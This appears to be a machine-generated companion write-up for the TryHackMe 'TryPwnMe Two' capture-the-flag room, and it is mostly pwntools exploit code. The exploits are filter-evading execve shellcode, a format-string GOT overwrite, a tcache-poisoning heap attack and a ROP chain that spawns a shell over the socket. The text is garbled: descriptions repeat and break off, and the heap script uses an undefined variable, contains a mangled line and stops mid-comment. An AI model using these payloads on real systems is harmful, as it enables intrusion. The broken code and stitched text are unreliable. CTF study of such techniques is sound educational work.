# TryPwnMe Two

> Companion write-up derived from a structured playbook.
> Technique ID: `TECH-E7474BF8EB75EC1A`
> Repository: ChrisPritchard/ctf-writeups
> Original path: tryhackme-rooms/trypwnmetwo.md
> Source: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/trypwnmetwo.md
> License: not stated
> Validation: unverified
> Verification: imported
> Category: binary_exploitation

**Category:** `binary_exploitation`
**Subcategory:** `buffer_overflow`
**Platform:** TryHackMe
**Difficulty:** 

## Description

This is a shell code executor: it reads 100 chars from the input, runs them through a function called 'forbidden' which looks for any use of \x0f \x05 (syscall), \x0f \x32 (sysenter) or \xcd \x80 (int 80, old fashioned syscall) and, if none of these are found, will then run the code as if it was a function. So what can you do with a < 100 byte shellcode, where you can't use any syscalls (at least directly)? The solution is to use some self-modifying shellcode: 1. we execute /bin/sh via execve as normal. This is setting up some stack variables and then invoking syscall (\x05\x0f) 2. instead of the syscall opcodes though, we put two nops \x90\x90 3. and at the beginning, before we set up args,

## Concept

This is a shell code executor: it reads 100 chars from the input, runs them through a function called 'forbidden' which looks for any use of \x0f \x05 (syscall), \x0f \x32 (sysenter) or \xcd \x80 (int 80, old fashioned syscall) and, if none of these are found, will then run the code as if it was a function. So what can you do with a < 100 byte shellcode, where you can't use any syscalls (at least directly)? The solution is to use some self-modifying shellcode: 1. we execute /bin/sh via execve as normal. This is setting up some stack variables and then invoking syscall (\x05\x0f) 2. instead of the syscall opcodes though, we put two nops \x90\x90 3. and at the beginning, before we set up args,

## Objective

Reproduce the documented solution for TryPwnMe Two and recover the flag.

## Validation Notes

Extracted from a public write-up; not independently reproduced or executed in a challenge environment.

## Indicators

- TryExecMe2
- TryExecMe2 (command 2)
- NotSpecified2
- NotSpecified2 (command 2)

## Tools

python, pwntools, gdb, strings, ghidra

## Phases

### analysis: TryExecMe2

This is a shell code executor: it reads 100 chars from the input, runs them through a function called 'forbidden' which looks for any use of \x0f \x05 (syscall), \x0f \x32 (sysenter) or \xcd \x80 (int 80, old fashioned syscall) and, if none of these are found, will then run the code as if it was a function. So what can you do with a < 100 byte shellcode, where you can't use any syscalls (at least directly)? The solution is to use some self-modifying shellcode: 1. we execute /bin/sh via execve as

```c
undefined8 main(void)
{
  char cVar1;
  code *__buf;
  
  setup();
  banner();
  __buf = (code *)mmap((void *)0xcafe0000,100,7,0x22,-1,0);
  puts("\nGive me your spell, and I will execute it: ");
  read(0,__buf,0x80);
  puts("\nExecuting Spell...\n");
  cVar1 = forbidden(__buf);
  if (cVar1 != '\0') {
    exit(1);
  }
  (*__buf)();
  return 0;
}

undefined8 forbidden(long param_1)
{
  ulong local_18;
  
  local_18 = 0;
  while( true ) {
    if (0x7e < local_18) {
      return 0;
    }
    if ((*(char *)(local_18 + param_1) == '\x0f') && (*(char *)(param_1 + local_18 + 1) == '\x05'))
    {
      puts("Forbidden spell detected!");
      return 1;
    }
    if ((*(char *)(local_18 + param_1) == '\x0f') && (*(char *)(param_1 + local_18 + 1) == '4')) {
      puts("Forbidden spell detected!");
      return 1;
    }
    if ((*(char *)(local_18 + param_1) == -0x33) && (*(char *)(param_1 + local_18 + 1) == -0x80))
    break;
    local_18 = local_18 + 1;
  }
  puts("Forbidden spell detected!");
  return 1;
}
```

### analysis: TryExecMe2 (command 2)

This is a shell code executor: it reads 100 chars from the input, runs them through a function called 'forbidden' which looks for any use of \x0f \x05 (syscall), \x0f \x32 (sysenter) or \xcd \x80 (int 80, old fashioned syscall) and, if none of these are found, will then run the code as if it was a function. So what can you do with a < 100 byte shellcode, where you can't use any syscalls (at least directly)? The solution is to use some self-modifying shellcode: 1. we execute /bin/sh via execve as

```python
from pwn import *

context.arch = 'amd64'
shellcode = asm('''
    lea rsi, [rip + syscall_location]
    mov ax, 0x7316
    xor ax, 0x7619 /* 0x7316 ^ 0x7619 = 0x050f */
    mov [rsi], ax
    
    /* execve setup */
    xor rdx, rdx
    push rdx
    mov rax, 0x68732f2f6e69622f /* /bin/sh */
    push rax
    mov rdi, rsp
    push rdx
    push rdi
    mov rsi, rsp
    mov rax, 59
    
syscall_location:
    nop
    nop
''')

# p = process('./TryExecMe2/tryexecme2')
p = remote('{target_ip}', 5002)

p.clean()
p.sendline(shellcode)
p.interactive()
```

### analysis: NotSpecified2

This is a format string vulnerability: Fairly standard. The binary has all protections but is not PIE, and the libc it uses is also provided. By testing with AAAAAAAA %6$p we find the offset to the buffer is 6. The goal will be to overwrite the got entry for something with libc.sym.system. However, we need a libc leak (as libc itself is PIE) to find the address of system... as the program only reads and writes once, we will need to loop main. The steps will be: 1. Use format string bug to overwr

```c
void main(void)
{
  long in_FS_OFFSET;
  char local_218 [520];
  undefined8 local_10;
  
  local_10 = *(undefined8 *)(in_FS_OFFSET + 0x28);
  setup();
  banner();
  puts("Please provide your username:");
  read(0,local_218,0x200);
  printf("Thanks ");
  printf(local_218);
  exit(0x539);
  return;
}
```

**Expected:** output will include sh: 1: Thanks: not found.

### analysis: NotSpecified2 (command 2)

This is a format string vulnerability: Fairly standard. The binary has all protections but is not PIE, and the libc it uses is also provided. By testing with AAAAAAAA %6$p we find the offset to the buffer is 6. The goal will be to overwrite the got entry for something with libc.sym.system. However, we need a libc leak (as libc itself is PIE) to find the address of system... as the program only reads and writes once, we will need to loop main. The steps will be: 1. Use format string bug to overwr

```python
from pwn import *

elf = context.binary = ELF("./NotSpecified2/notspecified2")
libc = ELF("./NotSpecified2/libc.so.6")
ld = ELF("./NotSpecified2/ld-linux-x86-64.so.2")

# p = process([ld.path, elf.path], env={"LD_PRELOAD": libc.path})
p = remote('{target_ip}', 5000)
p.recvuntil(b"Please provide your username:\x0a")

# offset found with p.sendline(b'AAAAAAAA %6$p')
offset = 6

# make main loop by changing the final exit to the start of main
payload = fmtstr_payload(6, {elf.got.exit : elf.sym.main})
p.sendline(payload)

p.recvuntil(b"Please provide your username:\x0a")

# on second loop leak printf address to calculate libc base
payload = b"%7$s||||" + p64(elf.got.puts)
p.sendline(payload)

result = p.recvuntil(b"Please provide your username:\x0a")

puts_address = u64(result[7:13].ljust(8, b'\x00'))
libc.address = puts_address - libc.sym.puts

# set printf to system on third loop
payload = fmtstr_payload(6, {elf.got.printf : libc.sym.system})
p.sendline(payload)

p.recvuntil(b"Please provide your username:\x0a")

# any input provided for your 'username' will be passed to system for execution - something of a restricted shell
p.interactive()
```

**Expected:** output will include sh: 1: Thanks: not found.

### analysis: TryaNote

This is a heap challenge; the application accepts one of five commands: create, show, update and delete, which all manipulate heap memory, and 'win', which will pass an argument to one of the previously created memory regions, treating that region as a function. The goal is to therefore create a memory region that maps to system, and then pass it the memory address (as it takes unsigned longs, %lu) as an argument. Only 32 locations can be 'created', each with a max size of 4096 (0x1000). Notably

```c
void win(void)
{
  uint index;
  undefined8 param_1;
  code *func;
  long local_10;
  
  puts("Enter the index:");
  index = read_opt();
  if ((index < 0x20) && (*(long *)(chunks + (ulong)index * 8) != 0)) {
    puts("Enter the data:");
    __isoc99_scanf(&fmt,&param_1); // fmt = %lu
    func = (code *)**(undefined8 **)(chunks + (ulong)index * 8);
    (*func)(param_1);
  }
  else {
    puts("Invalid index.");
  }
  return;
}
```

**Expected:** show, update and delete, which all manipulate heap memory, and 'win', which will pass an argument to one of the previously created memory regions, treating that region as a function.

### analysis: TryaNote (command 2)

This is a heap challenge; the application accepts one of five commands: create, show, update and delete, which all manipulate heap memory, and 'win', which will pass an argument to one of the previously created memory regions, treating that region as a function. The goal is to therefore create a memory region that maps to system, and then pass it the memory address (as it takes unsigned longs, %lu) as an argument. Only 32 locations can be 'created', each with a max size of 4096 (0x1000). Notably

```python
from pwn import *

elf = context.binary = ELF("./tryanote")
libc = ELF("./libc.so.6")
ld = ELF("./ld-2.35.so")

# p = process(elf.path, env={"LD_PRELOAD": libc.path})
p = remote('{target_ip}', 5001)

def create(size, data):
    try:
        size = str(size).encode("ascii")
        p.sendline(b"1")
        p.recvuntil(b"Enter entry size:\n")
        p.sendline(size)
        p.recvuntil(b"Enter entry data:\n")
        p.sendline(data)
        p.recvuntil(b"Entry created at index ")
        index = p.recvline()
        p.recvuntil(b">>")
        return int(index.strip())
    except:
        print(p.clean())
        exit()

def read(index):
    index = str(index).encode("ascii")
    p.sendline(b"2")
    p.recvuntil(b"Enter entry index:\n")
    p.sendline(index)
    result = p.recvuntil(b"[1]")
    result = result[:-4]
    p.recvuntil(b">>")
    return result.strip()

def update(index, data):
    try:
        index = str(index).encode("ascii")
        p.sendline(b"3")
        p.recvuntil(b"Enter entry index:\n")
        p.sendline(index)
        p.recvuntil(b"Enter data:\n")
        p.sendline(data)
        p.recvuntil(b">>")
    except:
        print(p.clean())
        exit()

def delete(index):
    index = str(index).encode("ascii")
    p.sendline(b"4")
    p.recvuntil(b"Enter entry index:\n")
    p.sendline(index)
    p.recvuntil(b">>")

p.recvuntil(b">>")

# first create a large chunk (too big for any bin but unsorted when freed)
# then create a small chunk after, so when the large chunk is freed it must go into a bin (rather than return to the unallocated space)
# the unsorted bin placement will put both a libc and a stack address into the chunk, which we can then read and leak

create(2000, b"") # index 0
create(8, b"") # index 1
delete(0) # delete the large bin, sending it to unsorted. a libc address will be put inside (the unsorted bin head pointer)

create(32, b"AAAAAAA") # index 2
libc_leak = u64(read(2)[8:].ljust(8, b'\x00'))
libc_offset = 0x21A1C0 # subtract address in gdb from libc base as shown by vmmap command
libc.address = libc_leak - libc_offset
print("libc base:", hex(libc.address))

update(2, b"AAAAAAAABBBBBBB")
heap_leak = u64(read(2)[16:].ljust(8, b'\x00'))
heap_offset = 0x290 # subtract address in gdb from heap base as shown by vmmap command
heap_base = heap_leak - heap_offset
print("heap base:", hex(heap_base))

# goal is now to get a chunk to be allocated at the location of the chunks list
# we need to: find the stack via libc, find the program via the stack, calculate chunks offset
# load system into a chunks address, run win() with the address of /bin/sh

# with a heap address we can achieve tcache poisoning, allowing us to allocate at arbitrary locations
# the heap addr is used to cipher the target. we must also ensure its stack aligned (% 16 = 0)
# https://github.com/shellphish/how2heap/blob/master/glibc_2.35/tcache_poisoning.c

# first leak a stack adress stored in libc

create(128, b"") # index 3
create(128, b"") # index 4
delete(3)
delete(4)

# tcache is now 4 > 12)

# we overwrite the link from index 4 to index 3 with a target address
update(4, target_cipher.to_bytes(8, "little"))

create(128, b"") # index 5. uses index 4 space. next allocation will be at target
create(128, b"AAAAAAAABBBBBBB") # index 6. should be at target
stack_leak = u64(read(6)[16:].ljust(8, b'\x00'))
print("stack leak:", hex(stack_leak))

# next leak a binary address from the stack

create(128, b"") # index 7
create(128, b"") # index 8
delete(7)
delete(8)

index_8_addr = heap_base + 0x480
target = stack_leak - 0x30
offset = target % 16
target = target // 16 * 16
print("aligned target:", hex(target))
target_cipher = target ^ (index_8_addr >> 12)

update(8, target_cipher.to_bytes(8, "little"))

create(128, b"") # index 9. uses index 8 space. next allocation will be at target
create(128, b"X" * offset + b"AAAAAAAABBBBBBB") # index 10. should be at target
bin_leak = u64(read(10)[offset+16:].ljust(8, b'\x00'))
bin_base = bin_leak - 0x1165
print("bin base:", hex(bin_base))

# penultimately, gain control of the 'chunks' array used by the program and insert libc.sym.system

create(128, b"") # index 11
create(128, b"") # index 12
delete(11)
delete(12)

chunks_base = bin_base + 0x4060
print("chunks base:", hex(chunks_base))
target = chunks_base
offset = target % 16
target = target // 16 * 16
print("aligned target:", hex(target))
target_cipher = target ^ (index_8_addr >> 12)

update(12, target_cipher.to_bytes(8, "little"))

create(128, b"") # index 13. uses index 12 space. next allocation will be at chunks array

# the win function will read the address at an index, and call the address STORED in that address.
# so we set index 0 to store the location of index 1, and
```

**Expected:** show, update and delete, which all manipulate heap memory, and 'win', which will pass an argument to one of the previously created memory regions, treating that region as a function.

### analysis: Slow Server

This is a binary that simulates a webserver; it does some weird operations with memory though, which can make decompiling it difficult (as both ghidra and binary ninja get confused by what they say). But basically: 1. it listens for connections on :5555 2. when one is received, it checks if its a GET, POST or DEBUG request, and hands off to the appropriate functions 3. handle_debug_request takes the path value and adds it to sprintf, before printing the result - this is a format string vulnerabi

```python
from pwn import *

target = b"{target_ip}"
context.log_level='warn'

def debug(path, specific_target = target, body = b''):
    p = remote(specific_target, 5555)
    if len(body) > 0:
        body = b'\x0a\x0a' + body
    p.sendline(b'DEBUG '+path+b' X' + body)
    return p.recvall()

def read_addr(addr_of_addr):
    leak = debug(f'%147$s'.encode(), body=p64(addr_of_addr))
    return u64(leak.ljust(8, b'\x00'))

# the following pinpoints the libc version by leaking three addresses
# these can then be used with https://libc.blukat.me to pinpoint the remote libc
# identified as libc6_2.35-0ubuntu3.X_amd64, probably on ubuntu 22.04

bin_base = int(debug(b'%136$p'), 16) - 0x1780
free_leak = read_addr(bin_base + 0x3f18)
# print(hex(free_leak)) # free
# print(hex(read_addr(bin_base + 0x3f20))) # fread
# print(hex(read_addr(bin_base + 0x3f28))) # write
# exit()

# the commented out offsets were for my local libc version, which was 2.61 or something.

# readelf -s /lib64/libc.so.6 | grep free
libc_base = free_leak - 0x0a53e0 # 0x1f4fd0
print(hex(libc_base))

sockfd = p64(4)

# ROPgadget --binary /lib64/libc.so.6 | grep ': ret$'
ret = p64(libc_base + 0x029139)# 0x028a41)
# ROPgadget --binary /lib64/libc.so.6 | grep 'pop rdi ; ret$'
pop_rdi_ret = p64(libc_base + 0x02a3e5)# 0x02b685)
# ROPgadget --binary /lib64/libc.so.6 | grep 'pop rsi ; ret$'
pop_rsi_ret = p64(libc_base + 0x02be51)# 0x02d1f1)
# strings -a -t x /lib64/libc.so.6 | grep /bin/sh
bin_sh = p64(libc_base + 0x1d8678)# 0x1b6ea4)
# readelf -s /lib64/libc.so.6 | grep system
system = p64(libc_base + 0x050d70)# 0x05672e)
# readelf -s /lib64/libc.so.6 | grep dup2
dup2 = p64(libc_base + 0x115010)# 0x10b27e)

payload = flat([
    b'A'*24,
    ret,

    pop_rdi_ret, sockfd,
    pop_rsi_ret, p64(0),
    dup2,

    pop_rdi_ret, sockfd,
    pop_rsi_ret, p64(1),
    dup2,

    pop_rdi_ret, sockfd,
    pop_rsi_ret, p64(2),
    dup2,

    pop_rdi_ret, bin_sh,
    ret,
    system
])

p = remote(target, 5555)
p.sendline(b'POST '+payload+b' X')
p.interactive()
```

## Source

- Repository: `ChrisPritchard/ctf-writeups`
- Path: `tryhackme-rooms/trypwnmetwo.md`
- Commit: `44f7d6b618d32e84c253de469c92d5eaefad8602`
- URL: https://github.com/ChrisPritchard/ctf-writeups/blob/44f7d6b618d32e84c253de469c92d5eaefad8602/tryhackme-rooms/trypwnmetwo.md

This companion is a derived methodology document, not a copy of the
original article. See the source URL for the author's full text.
